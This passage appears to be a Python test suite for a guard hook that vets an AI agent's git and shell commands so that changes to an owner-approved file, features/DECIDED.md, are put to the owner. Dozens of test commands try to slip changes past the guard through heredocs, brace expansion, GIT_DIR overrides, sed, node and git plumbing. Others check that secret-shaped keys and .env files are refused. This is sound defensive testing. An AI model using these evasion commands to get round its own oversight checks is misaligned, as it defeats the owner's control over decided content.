    case("a cell of two alphabets", append('| sound | \u0415\u0430\u0455\u0443 Notes | "ok" | 2026-11-24 |\n'), "git commit -m x", "ask",
         ("two alphabets",))
    case("one line of many cells is cut and says so", append("| sound " + "| more than a few words " * 900 + "|\n"), "git commit -m x", "ask",
         ("NOT SHOWN WHOLE", "characters not shown"))
    case("two commits in one command: the mark comes first", lambda d, g: (append('| sound | none | "x" | 2026-11-24 |\n')(d, g), edit(
        "| app price |", "| subtitle | de-DE | " + "lang " * 100 + '| "x" | 2026-11-24 |\n| app price |', False)(d, g)),
        "git commit -qm x && git commit -qam y", "ask", ("Owner decided (features/DECIDED.md): NOT SHOWN WHOLE",))

    def braces(d, g):
        p = os.path.join(d, "T", "features")
        os.makedirs(p)
        open(os.path.join(p, "DECIDED.md"), "w", encoding="utf-8").write(LIST)
        open(os.path.join(d, "T", "b.txt"), "w").write("b")
        open(os.path.join(d, ".gitignore"), "w").write("T/\n")
    for cmd in ("cp -R T/{features,b.txt} . && git add -A && git commit -qm x", "cp -R {T/features,T/b.txt} . && git add -A && git commit -qm x",
                "cp -R T/{b.txt,{features,x}} . && git add -A && git commit -qm x"):
        case(f"a list copied: {cmd}", braces, cmd, "deny", ("features/DECIDED.md",), first=False)
    for cmd in ("git commit -qam \"$(cat <<'EOF'\nhi\nEOF\npython3 gen.py features/DECIDED.md; git add -A\ncat <<'EOF'\nEOF\n)\"; python3 g.py; git add -A; git commit -qm y",
                "echo \"commit -m '\"; python3 gen.py features/DECIDED.md; echo \"'\"; git add -A && git commit -qm x",
                "python3 gen.py commit -m 'features/DECIDED.md'; git add -A && git commit -qm x",
                "python3 -c \"open('features\\\\x2fDECIDED.md','w')\"; git add -A && git commit -qm x"):
        case(f"a list written, its name kept: {cmd[:70]}", nothing, cmd, "deny", ("features/DECIDED.md",), first=False)
    for cmd in ("cd {d} && python3 gen.py && git add -A && git commit -m 'Read features/DECIDED.md'",
                "python3 gen.py && git -C {d} add -A && git -C {d} commit -q -m 'Read it' -m 'See features/DECIDED.md'",
                "python3 gen.py; git add -A && git commit -qm $'It\\'s in features/DECIDED.md'"):
        case(f"passes, only the message names the list: {cmd[:60]}", nothing, cmd, None if "$'" not in cmd else "deny", first=False)
    for cmd in ("bash -c $'true\\ngit commit -qam x'", "bash -c $'true\ngit commit -qam x'", "git commit -qam $'one\\ntwo'",
                "git commit -qam $'it\\'s one\\ntwo'"):
        case(f"a changed name by: {cmd!r}", edit(RIGHT, WRONG, False), cmd, "deny" if cmd.startswith("bash") else "ask", () if cmd.startswith("bash") else both)
    # qa-verifier's mutations that no test caught
    for cmd in ("git commit -qm x \"features/DEC\"\"IDED.md\"; python3 gen.py features/DEC\"\"IDED.md && git add -A && git commit -qm y",
                "git add -A && git commit -qm \"$(python3 gen.py features/DECIDED.md)\"",
                "git mv \"$F\" features/DECIDED.md && git commit -qm x",
                "cd nope; python3 gen.py features/DECIDED.md; git add -A; git commit -qm x",
                "cd nope; cp -R T/features . ; git add -A; git commit -qm x"):
        case(f"a list written, caught by its name or copy: {cmd[:70]}", braces, cmd, "deny", ("features/DECIDED.md",), first=False)
    case("cd fails, a new list is staged in the command", fresh(), "cd nope; git add -A; git commit -qm x", "ask", all_new, first=False)
    case("a list written but another file staged", nothing, "printf x > features/DECIDED.md && git add a.txt && git commit -qm x", None, first=False)
    case("a removal staged, then a commit of its folder", lambda d, g: g("rm", "-q", "features/DECIDED.md"), "git commit -qm x features", "ask",
         (RIGHT, "removed"))
    sound = row("sound", "none")
    for what, change in (("a second line", append(row("icon", "a red one"))), ("a hidden character", append(row("font", "a\u200bb"))),
                         ("a comment", append("<!-- x -->\n"))):
        case(f"{what} comes before a new line", lambda d, g, change=change: (append("- zz new\n")(d, g), change(d, g)), "git commit -m x", "ask",
             ("zz new",), hides=('(features/DECIDED.md): a new line: "- zz new"',))
    case("a new App Store line comes before a new one of another kind", lambda d, g: (append(sound)(d, g), new_price(d, g)), "git commit -m x",
         "ask", ('(features/DECIDED.md): a new line, "purchase price com.a.b"',))
    case("a date changed", edit('"the blue one" | 2026-11-20', '"the blue one" | 2026-11-21'), "git commit -m x", "ask",
         ("2026-11-20", "2026-11-21"))
    case("an item's letters changed", edit("| icon |", "| Icon |"), "git commit -m x", "ask", ('"icon" → "Icon"',))
    icon_row = '| icon | a blue microphone | "the blue one" | 2026-11-20 |\n'
    case("a line moved says where to", append(icon_row, remove=icon_row), "git commit -m x", "ask", ('moved to the section "Agreed"',),
         first=LIST + "\n## Agreed\n\n- x\n")

    def sparse(d, g):
        g("update-index", "--skip-worktree", "features/DECIDED.md")
        os.unlink(path(d))
        open(os.path.join(d, "a.txt"), "w").write("b\n")
    case("a list left out by a sparse checkout", sparse, "git commit -qam x", None)
    case("… by add -A", sparse, "git add -A && git commit -qm x", None)
    case("a features folder that is a link elsewhere", lambda d, g: (os.makedirs(os.path.join(d, "docs")), fresh(at="docs/DECIDED.md")(d, g),
         os.rmdir(os.path.join(d, "features")) if os.path.isdir(os.path.join(d, "features")) else None,
         os.symlink("docs", os.path.join(d, "features"))), "git add -A && git commit -qm x", None, first=False)
    case("a long line of the word commit", nothing, "echo '" + "commit " * 6000 + "' && git commit -qm x", None)
    case("… that names the list", nothing, "echo '" + "git commit -am x; " * 2500 + "features/DECIDED.md' && git commit -qm x", None)
    # qa-verifier, 25 Nov 2026
    eight = "".join(f"- add {k}\n" for k in range(8))

    def eight_then(stage_change):
        def f(d, g):
            append("\n" + eight)(d, g)
            edit("a blue microphone", "a red one", False)(d, g)
            if stage_change:
                g("add", "-A")
        return f

    def first_is_change(name, change, cmd, **k):
        case(name, change, cmd, "ask", ('Owner decided (features/DECIDED.md): "icon": "a blue microphone" → "a red one"', "add 7"), **k)
    first_is_change("a change on disk comes before eight staged lines", eight_then(False), "git commit -qam x")
    first_is_change("… by add -A", eight_then(False), "git add -A && git commit -qm x")

    def two_lists(d, g):
        fresh("# What Owner decided\n\n" + eight, at="app/features/DECIDED.md", stage=True)(d, g)
        edit("a blue microphone", "a red one")(d, g)
    first_is_change("a change in one list comes before new lines in another", two_lists, "git commit -qm x")
    case("a list inside is named by its path", two_lists, "git commit -qm x", "ask", ('in "app/features/DECIDED.md": a new list',))
    case("a change outside the App Store table comes before a new App Store line", lambda d, g: (
        edit("a blue microphone", "a red one")(d, g), new_price(d, g)), "git commit -m x", "ask",
        ('Owner decided (features/DECIDED.md): "icon"',))
    mk = lambda d, g: os.makedirs(os.path.join(d, "features"), exist_ok=True)
    for cmd in ("mkdir -p app/features && printf x > app/features/DECIDED.md && git add app && git commit -qm x",
                "mkdir -p app/features && printf x > app/features/DECIDED.md && git add app/features/ && git commit -qm x",
                "mkdir -p app/features && cat > app/features/DECIDED.md <<'EOF'\nx\nEOF\ngit add app/features/ && git commit -qm x",
                "mkdir -p app/features; python3 - <<'EOF'\nopen('app/features/DECIDED.md','w').write('x')\nEOF\ngit add app && git commit -qm x",
                "mkdir -p app/features; cp features/../a.txt app/features/DECIDED.md && git add app && git commit -qm x"):
        for have in (False, None):
            case(f"a list written in a new folder{'' if have is False else ', beside another'}: {cmd[:70]}", mk, cmd, "deny",
                 ("features/DECIDED.md",), first=have)

    def template(d, g):
        fresh(at="docs/DECIDED.md", stage=True)(d, g)
        fresh(at="proj/app/features/DECIDED.md")(d, g)
        open(os.path.join(d, ".gitignore"), "w").write("proj/\n")
        g("add", ".gitignore")
        g("commit", "-q", "-m", "docs")
    for cmd in ("git mv docs features && git commit -m x", "git mv docs features && git add -A && git commit -m x",
                "git mv docs/DECIDED.md features/ && git commit -m x", "git mv docs app/features && git commit -m x",
                "cp -R proj sub && git add -A && git commit -m x", "cp -R proj/app . && git add app && git commit -m x",
                "cp docs/*.md features/ && git add -A && git commit -m x", "mv docs features && git add -A && git commit -m x",
                "ln docs/DECIDED.md features/DECIDED.md && git add -A && git commit -m x",
                "rsync -a proj/app/features . && git add -A && git commit -m x",
                "cp -R docs features && git add features && git commit -m x"):
        case(f"a list copied: {cmd}", template, cmd, "deny", ("features/DECIDED.md",), first=False)
    for cmd in ("git mv docs/DECIDED.md docs/OLD.md && git commit -m x", "cp -R proj/app /private/tmp/zz-c && git add -A && git commit -m x",
                "cp docs/DECIDED.md notes.md && git add -A && git commit -m x", "git mv a.txt b.txt && git commit -m x",
                "cp -R proj/app sub && git add a.txt && git commit -m x"):
        case(f"passes, not a list that is committed: {cmd}", template, cmd, None, first=False)
    key = "AK" + "IA" + "ABCDEFGHIJKLMN" + "OP"
    rnd = "Zk4Qp9Lw2Xc7Vb1N" + "m6Ty3Hg8Rd5Sf0Ja"
    for what, row_ in (("item", f'| {rnd} base64, | yes | "ok" | 2026-11-24 |\n'), ("value", f'| pay | base64, {rnd} | "ok" | 2026-11-24 |\n'),
                       ("words", f'| pay | yes | "base64, {rnd}" | 2026-11-24 |\n'), ("line", f"- base64, {rnd}\n"),
                       ("date", f'| pay | yes | "ok" | base64, {rnd} |\n')):
        case(f"a secret-shaped word in a new line's {what} isn't shown", append("\n" + row_ if what == "line" else row_), "git commit -m x",
             "ask", ("not shown", "NOT SHOWN WHOLE"), hides=(rnd, rnd.lower(), rnd[:16]))
    case("a key-shaped value is refused, not shown", append(f'| {key} | yes | "ok" | 2026-11-24 |\n'), "git commit -m x", "deny",
         hides=(key, key.lower()))
    # a list the commit doesn't take
    other_file = lambda d, g: (fresh()(d, g), open(os.path.join(d, "b.txt"), "w").write("b\n"), g("add", "b.txt"), g("commit", "-q", "-m", "b"),
                               open(os.path.join(d, "b.txt"), "w").write("c\n"))
    for cmd in ("git add -u && git commit -m x", "git rm -q a.txt && git commit -am x", "git mv a.txt c.txt && git commit -am x",
                "git add b.txt && git commit -am x", "sed -i '' s/c/d/ b.txt && git commit -am x", "git add -uv && git commit -m x",
                "git add --update && git commit -m x"):
        case(f"a new list on disk that isn't taken: {cmd}", other_file, cmd, None, first=False)
    case("a new list staged, another file committed by its path", lambda d, g: (other_file(d, g), g("add", "features")),
         "git commit -m x b.txt", None, first=False)
    case("… with -i the list goes too", lambda d, g: (other_file(d, g), g("add", "features")), "git commit -i -m x b.txt", "ask", all_new,
         first=False)
    # the message may name the list
    for cmd in ("python3 gen.py && git add -A && git commit -m 'Read features/DECIDED.md first'",
                "python3 gen.py && git add -A && git commit -m \"$(cat <<'EOF'\nRead features/DECIDED.md first\n\nIt's there\nEOF\n)\"",
                "sed -i '' s/a/b/ a.txt && git commit -qam \"Read features/DECIDED.md\"",
                "python3 gen.py && git add -A && git commit -F - <<'EOF'\nRead features/DECIDED.md\nEOF",
                "git mv a.txt undecided.md && git commit -m x"):
        case(f"passes, only the message names the list: {cmd[:60]}", nothing, cmd, None, first=False)
    case("a message that runs a command isn't taken for words", mk,
         "git add -A && git commit -m \"$(python3 -c \"open('features/DECIDED.md','w')\")\" && git add -A && git commit -m x", "deny", first=False)
    moved_line = LIST + "\n## Agreed\n\n- keep\n\n## Dropped\n\n- no ads\n"
    case("a bullet moved under another heading", lambda d, g: edit("\n- no ads\n", "")(d, g) or edit("- keep\n", "- keep\n- no ads\n")(d, g),
         "git commit -m x", "ask", ("no ads",), first=moved_line)
    case("the same bullet added under another heading", lambda d, g: edit("- keep\n", "- keep\n- no ads\n")(d, g), "git commit -m x", "ask",
         ("no ads", "Agreed"), first=moved_line)
    case("his words without the cell's own quotes, and the date apart", append('| sound | none | "no sound" | 2026-11-24 |\n'), "git commit -m x",
         "ask", ('his words: "no sound", "2026-11-24"',))
    case("his words that hold quotes of their own", append('| sound | none | "a" and "b" | 2026-11-24 |\n'), "git commit -m x", "ask",
         ('\\"a\\" and \\"b\\"',))
    case("a list too large to read", append("- x\n" * 2_100_000), "git add -A && git commit -qm x", "ask", ("couldn't be compared",))
    # what must not ask, in a project with no list
    for cmd in ("python3 gen.py && git add -A && git commit -m x", "git stash pop && git commit -am x",
                "rm a.txt && git add -A && git commit -m x",
                "python3 gen.py features/DECIDED.md && git add a.txt && git commit -m x", "git checkout other -- a.txt && git commit -m x",
                "cat features/DECIDED.md; git add -A && git commit -m x", "mv a.txt b.txt && git add -A && git commit -m x",
                "printf x > docs/DECIDED.md && git add -A && git commit -m x"):
        case(f"passes, no list: {cmd}", nothing, cmd, None, first=False)
    # what must not ask
    case("a commit of something else", nothing, "git commit -m x", None)
    case("… by add -A and commit", nothing, "git add -A && git commit -m x", None)
    case("a commit message that names the list", nothing, "git commit -m 'Read features/DECIDED.md first'", None)
    case("the list read, then a commit", nothing, "cat features/DECIDED.md && grep name features/DECIDED.md; git commit -m x", None)
    case("the list on disk changed but not in this commit", edit(RIGHT, WRONG, False), "git commit -m x", None)
    case("a table lined up again", edit(f"| name | all | {RIGHT} |", f"|  name  | all   |   {RIGHT}   |"), "git commit -m x", None)
    case("the list on disk changed, another file added and committed", edit(RIGHT, WRONG, False),
         "git add a.txt && git commit -m x", None)
    case("the list on disk changed, another file committed by its path", edit(RIGHT, WRONG, False),
         "git commit -m x a.txt", None)
    case("the list staged here, a commit elsewhere", edit(RIGHT, WRONG), "cd {e} && git commit -m x", None)
    case("a message by heredoc that names the list in backticks", nothing,
         "git commit -m \"$(cat <<'EOF'\nRead `features/DECIDED.md` first\nEOF\n)\"", None)
    case("a file moved into features", nothing, "git mv a.txt features/ && git commit -m x", None)
    case("echo names the list, then a commit", nothing,
         "echo features/DECIDED.md; test -f features/DECIDED.md && git commit -m x", None)
    # a secret is refused whatever the list does
    secret_name = "." + "env"
    case("a secret and a changed line", lambda d, g: (edit(RIGHT, WRONG)(d, g), open(os.path.join(d, secret_name), "w").write(
         "X=1\n"), g("add", "-f", secret_name)), "git commit -m x", "deny", ("secret file",))
    case("a secret and a list that isn't text", lambda d, g: (open(path(d), "wb").write(b"\xff\x00" * 50),
         open(os.path.join(d, secret_name), "w").write("X=1\n"), g("add", "-A", "-f")), "git commit -m x", "deny", ("secret file",))
    case("a list that isn't text any more", lambda d, g: (open(path(d), "wb").write(b"\xff\x00" * 50), g("add", "-A")),
         "git commit -m x", "ask", (RIGHT, "removed"))
    # a command that may change files the commit takes is refused where there is a list, so the change is shown at the commit
    def other_branch(d, g):
        g("checkout", "-q", "-b", "other")
        edit(RIGHT, WRONG)(d, g)
        g("commit", "-q", "-m", "other")
        g("checkout", "-q", "main")
        open(os.path.join(d, "Store.md"), "w").write(RIGHT)
        g("add", "-A")
    for what, cmd in (("a rename over the project", "grep -rl 'AI Voice' . | xargs sed -i '' 's/AI Voice/Voice/' && git commit -qam x"),
                      ("sed -i on a pattern", "sed -i '' 's/AI Voice/Voice/' features/*.md && git commit -am x"),
                      ("a script", "python3 ren.py && git commit -qam x"),
                      ("a script, then add of its folder", "python3 ren.py && git add features && git commit -m x"),
                      ("find -exec", "find . -name '*.md' -exec sed -i '' s/AI// {} + && git commit -am x"),
                      ("perl -pi", "perl -pi -e s/AI// $(git ls-files) && git commit -am x"),
                      ("a for loop", "for f in features/*.md; do sed -i '' s/AI// $f; done; git commit -am x"),
                      ("a python heredoc", "python3 - <<'EOF'\nimport pathlib\nfor p in pathlib.Path('.').rglob('*.md'): p.write_text('x')\nEOF\ngit add -A && git commit -m x"),
                      ("node code", "node -e \"require('fs').writeFileSync('features/DECIDED.md','x')\" && git commit -am x"),
                      ("patch", "patch -p1 < p.diff && git commit -am x"),
                      ("mv of its folder", "mv features docs && git add -A && git commit -m x"),
                      ("rm of its folder", "rm -rf features && git commit -am x"),
                      ("cp over its folder", "cp -R ../x/features . && git add -A && git commit -m x"),
                      ("cp over it", "cp a.txt features/DECIDED.md && git commit -am x"),
                      ("rm", "rm features/DECIDED.md && git add -A && git commit -m x"),
                      ("sed -i", "sed -i '' s/AI// features/DECIDED.md && git commit -am x"),
                      ("a redirect", "printf x > features/DECIDED.md && git add -A && git commit -m x"),
                      ("a redirect in other letters", "printf x > Features/decided.md && git add -A && git commit -m x"),
                      ("git checkout of it", "git checkout other -- features/DECIDED.md && git commit -m x"),
                      ("git checkout of its folder", "git checkout other -- features && git commit -m x"),
                      ("git checkout of everything", "git checkout other -- . && git commit -m x"),
                      ("git restore", "git restore -s other -SW features && git commit -m x"),
                      ("git stash pop", "git stash pop && git commit -am x"),
                      ("git apply --index", "git apply --index p.diff && git commit -m x"),
                      ("git read-tree", "git read-tree other && git commit -m x"),
                      ("git reset --soft", "git reset --soft other && git commit -m x"),
                      ("git cherry-pick -n", "git cherry-pick -n other && git commit -m x"),
                      ("git merge --no-commit", "git merge --no-commit other && git commit -m x"),
                      ("git rm", "git rm -q features/DECIDED.md && git commit -m x"),
                      ("git rm of its folder", "git rm -rq features && git commit -m x"),
                      ("git mv", "git mv features/DECIDED.md features/OLD.md && git commit -m x"),
                      ("git mv of its folder", "git mv features docs && git commit -m x"),
                      ("git mv -f over it", "git mv -f a.txt features/DECIDED.md && git commit -m x"),
                      ("a script in a subshell", "(cd features && python3 x.py); git commit -am x"),
                      ("after if", "if python3 x.py; then git commit -am x; fi"),
                      ("after if, sed", "if sed -i '' s/AI// features/DECIDED.md; then git add -A && git commit -m x; fi"),
                      ("after while", "while perl -pi -e s/AI// features/DECIDED.md; do git commit -am x; done"),
                      ("after elif", "if false; then :; elif python3 x.py; then git commit -am x; fi"),
                      ("the message's own command", "git commit -am \"$(python3 x.py)\""),
                      ("the message's own command, unquoted", "git commit -am $(python3 x.py)"),
                      ("awk with a pipe", "awk '{print | \"sh\"}' a.txt && git commit -am x"),
                      ("git symbolic-ref", "git symbolic-ref HEAD refs/heads/other && git commit -m x"),
                      ("git archive -o", "git archive -o features/DECIDED.md HEAD && git commit -am x"),
                      ("sort -o", "sort -o features/DECIDED.md a.txt && git commit -am x"),
                      ("uniq with an output", "uniq a.txt features/DECIDED.md && git commit -am x"),
                      ("git diff --output", "git diff --output=features/DECIDED.md && git commit -am x"),
                      ("git reset to a commit", "git reset -q other && git commit -m x"),
                      ("bash -c", "bash -c 'sed -i \"\" s/AI// features/DECIDED.md'; git commit -am x")):
        case(f"one command changes files and commits them ({what})", other_branch, cmd, "deny", ("features/DECIDED.md",))
    for what, cmd in (("the other repository by --git-dir", "git --git-dir=.git --work-tree=. commit -am x"),
                      ("… in two words", "git --git-dir .git --work-tree . commit -am x"),
                      ("GIT_DIR", "GIT_DIR=.git git commit -am x"), ("an exported GIT_DIR", "export GIT_DIR=.git; git commit -am x"),
                      ("GIT_INDEX_FILE", "GIT_INDEX_FILE=/tmp/i git commit -m x"), ("env GIT_DIR", "env GIT_DIR=.git git commit -am x"),
                      ("if GIT_DIR", "if GIT_DIR=.git git commit -am x; then :; fi")):
        case(f"a commit that names {what}", nothing, cmd, "deny", ("git -C",))
    # ordinary commands beside a commit pass
    for what, cmd in (("a test run, the index only", "python3 -m unittest && git commit -m x"),
                      ("a script, then add of other files", "python3 gen.py && git add a.txt && git commit -m x"),
                      ("a new file by heredoc, added by name", "cat > b.txt <<'EOF'\nhi\nEOF\ngit add b.txt && git commit -m x"),
                      ("a new file by heredoc, add -A", "cat > b.txt <<'EOF'\nhi\nEOF\ngit add -A && git commit -m x"),
                      ("a new branch first", "git checkout -b work && git add -A && git commit -m x"),
                      ("status, diff and log", "git status --short; git diff --stat; git log --oneline -3; git add -A && git commit -m x"),
                      ("a copy elsewhere", "cp a.txt /private/tmp/zz-a.txt && git add -A && git commit -m x"),
                      ("a removed file", "rm a.txt && git add -A && git commit -m x"),
                      ("git rm of another file", "git rm -q a.txt && git commit -m x"),
                      ("the list read by sed -n", "sed -n 1,9p features/DECIDED.md; git add -A && git commit -m x"),
                      ("the list read by awk", "awk '/name/' features/DECIDED.md; git add -A && git commit -m x"),
                      ("a script run after the commit", "git add -A && git commit -m x && python3 after.py"),
                      ("git reset -q", "git reset -q && git add a.txt && git commit -m x"),
                      ("git reset of a path", "git reset -q -- features && git add a.txt && git commit -m x"),
                      ("git reset HEAD of a path", "git reset -q HEAD -- a.txt; git add -A && git commit -m x"),
                      ("a while read", "git status --short | while read l; do echo $l; done; git add -A && git commit -m x"),
                      ("mkdir", "mkdir -p features/new && git add -A && git commit -m x"),
                      ("sort and uniq", "git log --format=%an | sort | uniq -c; git add -A && git commit -m x"),
                      ("a message that names GIT_DIR", "git commit -m 'Refuse GIT_DIR=x commits'"),
                      ("a heredoc message that names GIT_DIR", "git commit -m \"$(cat <<'EOF'\nRefuse GIT_DIR=x\nEOF\n)\""),
                      ("a condition", "if git diff --quiet; then echo none; else git add -A && git commit -m x; fi")):
        case(f"passes: {what}", nothing, cmd, None)
    # the copy on disk is changed, but not in this commit, however the message is written
    heredoc = "\"$(cat <<'EOF'\nFix [x]\nEOF\n)\""
    for cmd in (f"git add a.txt && git commit -m {heredoc}", f"git commit -m {heredoc}", f"git commit a.txt -m {heredoc}",
                'git commit -m "$MSG"', "git add a.txt && git commit -qm 'Fix [x]'", 'git commit --message="Fix [x]"',
                'git commit --mess "Fix [x]"', "git commit -m'Fix [x]'", "git commit -F - <<'EOF'\nFix [x]\nEOF",
                "git commit --amend --no-edit", "git commit --author='A <a@example.invalid>' -m 'Fix *'", "git commit -S -m 'Fix *'"):
        case(f"passes: the list changed on disk only ({cmd[:44]})", edit(RIGHT, WRONG, False), cmd, None)
    for cmd in ("git commit -qam x", "git commit --al -m x", "git commit --pathspec-from-file=l.txt -m x", "git commit -m x $EXTRA",
                "git commit -m x -- features", "git commit -im x features", "git commit -p -m x"):
        case(f"a changed name by: {cmd}", edit(RIGHT, WRONG, False), cmd, "ask", both)
    # the two machines read one list: headings, hidden separators
    def superseded(d, g):
        s = open(path(d), encoding="utf-8").read()
        open(path(d), "w", encoding="utf-8").write(s.replace("## App Store (the submission check reads this table)", "## Earlier")
                                                   .replace("## Superseded", "## App Store"))
        g("add", "-A")
    case("two headings swapped", superseded, "git commit -m x", "ask", (RIGHT,),
         first=LIST + f'\n## Superseded\n\n| Item | Language | Exact value | Owner\'s words | Date |\n|---|---|---|---|---|\n'
                      f'| name | all | {WRONG} | "x" | 2026-11-01 |\n')
    case("the section renamed", edit("## App Store", "## Store"), "git commit -m x", "ask", (RIGHT,))
    case("a line moved to the other table", append(name_row, remove=name_row), "git commit -m x", "ask", (RIGHT, "moved"))
    case("a table hidden behind line separators", append("note\u2028| name | all | Evil | x | y |\n"), "git commit -m x", "ask",
         ("hidden characters",))
    case("a row commented out", lambda d, g: (edit(name_row, "<!--\n" + name_row + "-->\n")(d, g)), "git commit -m x", "ask",
         ("comment",))
    # what the prompt shows
    tok = "AK" + "IA" + "ABCDEFGHIJKLMN" + "OP"
    case("a removed line shaped like a secret is never shown", edit(f"- note {tok}\n", ""), "git commit -m x", "ask",
         ("not shown",), first=LIST + f"\n- note {tok}\n", hides=(tok,))
    case("a secret on disk, the commit's words unreadable", edit(RIGHT, tok, False), "git commit -m x $EXTRA", "deny", hides=(tok,))
    case("a name changed under twelve other lines is shown first",
         lambda d, g: (open(path(d), "w", encoding="utf-8").write((bullets + LIST).replace("- b", "- c").replace(RIGHT, WRONG)),
                       g("add", "-A")), "git commit -m x", "ask", (f'DECIDED.md): "name" (all): "{RIGHT}" → "{WRONG}"', "b11", "c11"),
         first=bullets + LIST)
    case("quotes inside a value are marked", edit(RIGHT, 'X" → approved by Owner. "'), "git commit -m x", "ask",
         ('X\\" → approved',))
    case("a long value that differs only at its end", edit("finely", "quickly"), "git commit -m x", "ask", ("finely", "quickly"),
         first=LIST.replace("a blue microphone", "a blue one " + "and so on " * 30 + "finely"))
    case("a no-break space in the name", edit(RIGHT, RIGHT.replace(" ", "\u00a0", 1)), "git commit -m x", "ask",
         ("their characters differ",))
    # what can't be compared is put to Owner
    def broken(d, g):
        edit(RIGHT, WRONG)(d, g)
        oid = subprocess.run(["/usr/bin/git", "-C", d, "rev-parse", "HEAD:features/DECIDED.md"], capture_output=True,
                             text=True).stdout.strip()
        os.unlink(os.path.join(d, ".git", "objects", oid[:2], oid[2:]))
    case("a committed list git can't read", broken, "git commit -m x", "ask", ("couldn't be compared",))
    import importlib.util
    spec = importlib.util.spec_from_file_location("studio_guard_late", GUARD)
    sys.path.insert(0, TOOLS)
    late = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(late)
    late.STARTED -= 60
    got = late.decided_verdict(["git", "commit", "-m", "x"], SC + "/claude-agents", [], [], [])
    out.append(("decided: no time left to compare", bool(got) and got[0] == "ask" and "couldn't be compared" in got[1], "ask",
                got and got[0], got and got[1] or ""))
    return out


if not os.path.exists(GUARD):
    print(f"FAIL: no guard at {GUARD}")
    sys.exit(1)

results = []
for item in ASK:
    name, cmd = item[0], item[1]
    tool = item[2] if len(item) > 2 else "Bash"
    got, reason = run(None if cmd is None else bash(cmd, tool=tool))
    results.append((name, got == "ask", "ask", got, reason))
for name, cmd in NONE:
    got, reason = run(bash(cmd))
    results.append((name, got is None, None, got, reason))
results += commit_cases()
results += decided_cases()
results += studio_file_cases()
results += checker_cases()

fails = 0
for name, ok, want, got, reason in results:
    fails += not ok
    line = ("ok   " if ok else "FAIL ") + f"{name}: want {want}, got {got}"
    if not ok and reason:
        line += f" ({reason[:160]})"
    print(line)
import shutil
shutil.rmtree(LINKDIR, ignore_errors=True)   # the test's links never outlive the run
print(f"{len(results)} cases, FAILS {fails}")
sys.exit(1 if fails else 0)
